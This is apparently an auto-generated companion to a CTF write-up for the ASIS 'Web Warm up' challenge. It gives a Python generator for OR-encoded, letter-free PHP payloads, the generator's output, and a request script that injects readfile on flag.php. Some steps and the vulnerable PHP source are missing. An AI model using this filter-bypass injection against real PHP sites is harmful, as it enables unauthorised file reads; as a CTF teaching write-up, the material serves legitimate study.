# Web Warm up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8FA72314570B4B02`
> Repository: rishitsaiya/ASIS-CTF-Writeups
> Original path: Web/Web Warm-up/README.md
> Source: https://github.com/rishitsaiya/ASIS-CTF-Writeups/blob/ebcacac8eeb10e20fc3172c88febe6f14ebae42e/Web/Web%20Warm-up/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

The main idea finding the flag is to find the flag using PHP injections.

## Concept

The main idea finding the flag is to find the flag using PHP injections.

## Objective

Reproduce the documented solution for Web Warm up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step-1:
- Step-3:
- Step-4:
- Step-5:

## Tools

python, strings, file

## Phases

### analysis: Step-1:

We are given a URL http://{target_ip}:5003/?view-source which greets us with this PHP script. We want to get contents of a file flag.php in this task. The PHP script is as follows:

### analysis: Step-3:

The following Gen.py will help to generate such payloads.

```py
#!/usr/bin/env python
from rich import print
import string

pay = "readfile('flag.php');"
w = {c:[] for c in pay}
cand = '0123456789!#$%&()*+,-./:;?@[]^_`{|}~"\''
for c in cand:
    if c not in string.ascii_letters:
        for d in cand:
            if d not in string.ascii_letters:
                f = chr(ord(c)|ord(d))
                if f in w and not w[f]:
                    w[f].append((c, d))

print(w)
one = []
two = []
for c in pay:
    one.append(w[c][0][0])
    two.append(w[c][0][1])
print(f'"{"".join(one)}"|"{"".join(two)}"')
```

### analysis: Step-4:

When we execute it in terminal using python3 Gen.py we obtain the following result:

```bash
{
    "'": [('!', '&')],
    '(': [('(', '(')],
    ')': [('!', '(')],
    '.': [('$', '*')],
    ';': [('0', '+')],
    'a': [('!', '@')],
    'd': [('$', '@')],
    'e': [('%', '@')],
    'f': [('&', '@')],
    'g': [('@', "'")],
    'h': [('(', '@')],
    'i': [(')', '@')],
    'l': [(',', '@')],
    'p': [('0', '@')],
    'r': [('2', '@')],
}
"2%!$&),%(!&,!@$0(0!!0"|"@@@@@@@@(&@@@'*@@@&(+"
```

### analysis: Step-5:

Next we use our final Solution.py to get the flag. The code for Solution.py would be as follows:

```py
#!/usr/bin/env python

import requests

url = 'http://{target_ip}:5003/'
payl = {
    'warmup': r"""
("2%!$&),%"|"@@@@@@@@")("&,!@$0(0"|"@@@'*@@@"); #Payloads produced before inserted here.
""".strip()
}
r = requests.get(url, params=payl)
print(r.text.split('"')[1])
```

## Source

- Repository: `rishitsaiya/ASIS-CTF-Writeups`
- Path: `Web/Web Warm-up/README.md`
- Commit: `ebcacac8eeb10e20fc3172c88febe6f14ebae42e`
- URL: https://github.com/rishitsaiya/ASIS-CTF-Writeups/blob/ebcacac8eeb10e20fc3172c88febe6f14ebae42e/Web/Web%20Warm-up/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
